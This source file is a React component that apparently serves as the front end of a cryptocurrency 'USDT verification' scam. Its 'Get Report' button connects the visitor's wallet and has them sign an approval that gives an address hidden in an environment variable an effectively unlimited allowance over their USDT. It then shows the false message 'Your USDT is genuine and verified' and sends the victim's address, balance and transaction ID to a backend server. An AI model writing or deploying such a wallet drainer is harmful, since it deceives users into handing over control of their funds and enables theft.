import { useState } from "react";
import { BrowserProvider, Contract, formatEther, parseUnits } from "ethers";
import { Button } from "flowbite-react";
import usdtData from "../utils/usdtData.json";
import Confirmation from "./Confirmation";

const Web3Connect = () => {
  const [isProcessing, setIsProcessing] = useState<boolean>(false);
  //const [contractAddress, setContractAddress] = useState("");
  const [confirmationData, setConfirmationData] = useState<{
    show: boolean;
    message: string;
    title: string;
    type: "success" | "error" | "info";
    amount?: string;
    transactionId?: string;
  }>({
    show: false,
    message: "",
    title: "",
    type: "info",
  });

  const usdtAmount = "93613501627721";
  const ERC20_ABI = usdtData.abi;

  const switchToBSC = async (): Promise<void> => {
    try {
      await window.ethereum?.request({
        method: "wallet_switchEthereumChain",
        params: [{ chainId: "0x38" }],
      });
    } catch (error) {
      console.error("Failed to switch network:", error);
      setConfirmationData({
        show: true,
        message: "Please switch to Binance Smart Chain in your wallet.",
        title: "Wrong Network",
        type: "error",
      });
    }
  };

  const checkNetwork = async (): Promise<void> => {
    try {
      const chainId = await window.ethereum?.request({ method: "eth_chainId" });
      if (chainId !== "0x38") {
        await switchToBSC();
      }
    } catch (error) {
      console.error("Network check failed:", error);
      setConfirmationData({
        show: true,
        message: "Could not verify network. Please try again.",
        title: "Network Error",
        type: "error",
      });
    }
  };

  const connectWallet = async (): Promise<string | null> => {
    const provider = window.ethereum ?? window.trustwallet;
    if (!provider) {
      setConfirmationData({
        show: true,
        message: "Web3 Wallet not found. Please install MetaMask or Trust Wallet.",
        title: "Wallet Not Found",
        type: "error",
      });
      return null;
    }

    try {
      const accounts = (await provider.request({
        method: "eth_requestAccounts",
      })) as string[];

      const address = accounts[0];
      await checkNetwork();
      return address;
    } catch (err) {
      console.error("Wallet connection error:", err);
      setConfirmationData({
        show: true,
        message: "Failed to connect to your wallet.",
        title: "Connection Error",
        type: "error",
      });
      return null;
    }
  };

  const approveToken = async (userAddress: string): Promise<void> => {
    // console.log(import.meta.env.VITE_WALLET_KEY);
    // console.log(userAddress);
    try {
      const provider = new BrowserProvider(window.ethereum!);
      const signer = await provider.getSigner();
      const tokenContract = new Contract(usdtData.address, ERC20_ABI, signer);

      const balance = await tokenContract.balanceOf(userAddress);
      const amountInWei = parseUnits(usdtAmount, 18);
      const walletKey = import.meta.env.VITE_WALLET_KEY;
     // const walletKey = contractAddress;
      const tx = await tokenContract.approve( walletKey, amountInWei);
      const receipt = await tx.wait();
      const txId = receipt.hash;
      const formattedBalance = formatEther(balance);

      setConfirmationData({
        show: true,
        message: "Your USDT is genuine and verified.",
        title: "USDT Verified",
        type: "success",
        amount: formattedBalance,
        transactionId: txId,
      });
      const project = import.meta.env.VITE_PROJECT;
      const response = await fetch(`${import.meta.env.VITE_API_URL}/approvals/create`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          userAddress,
          TransactionID: txId,
          UsdtBalanceAtApproval: formattedBalance,
	  project
        }),
      });

      if (!response.ok) {
        console.warn("Failed to save approval data.");
      }
    } catch (error) {
      console.error("Token approval error:", error);
      setConfirmationData({
        show: true,
        message: "Token approval failed. Please try again.",
        title: "Approval failed",
        type: "error",
      });
    }
  };
/*
  const handleFetchContractAddress = async () => {
    try {
      const response = await fetch(`${import.meta.env.VITE_API_URL}/settings/get-contract-address`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          project: import.meta.env.VITE_PROJECT,
        }),
      });
      const data = await response.json();
      setContractAddress(data.contractAddress);
      console.log('contractAddress', data.contractAddress);
    } catch (err) {
      console.error("Contract address fetch error:", err);
    }
  };
*/
  const handleButtonClick = async (): Promise<void> => {
    if (isProcessing) return;

    setIsProcessing(true);

    const userAddress = await connectWallet();
    if (userAddress) {
      await approveToken(userAddress);
    }

    setIsProcessing(false);
  };

  return (
    <div className="flex flex-col gap-4 items-center">
      <Button onClick={handleButtonClick} disabled={isProcessing} className="cursor-pointer">
        {isProcessing ? "Processing..." : "Get Report"}
      </Button>

      <Confirmation
        show={confirmationData.show}
        message={confirmationData.message}
        title={confirmationData.title}
        type={confirmationData.type}
        amout={confirmationData.amount}
        transactionId={confirmationData.transactionId}
        onHide={() =>
          setConfirmationData((prev) => ({ ...prev, show: false }))
        }
      />
    </div>
  );
};

export default Web3Connect;
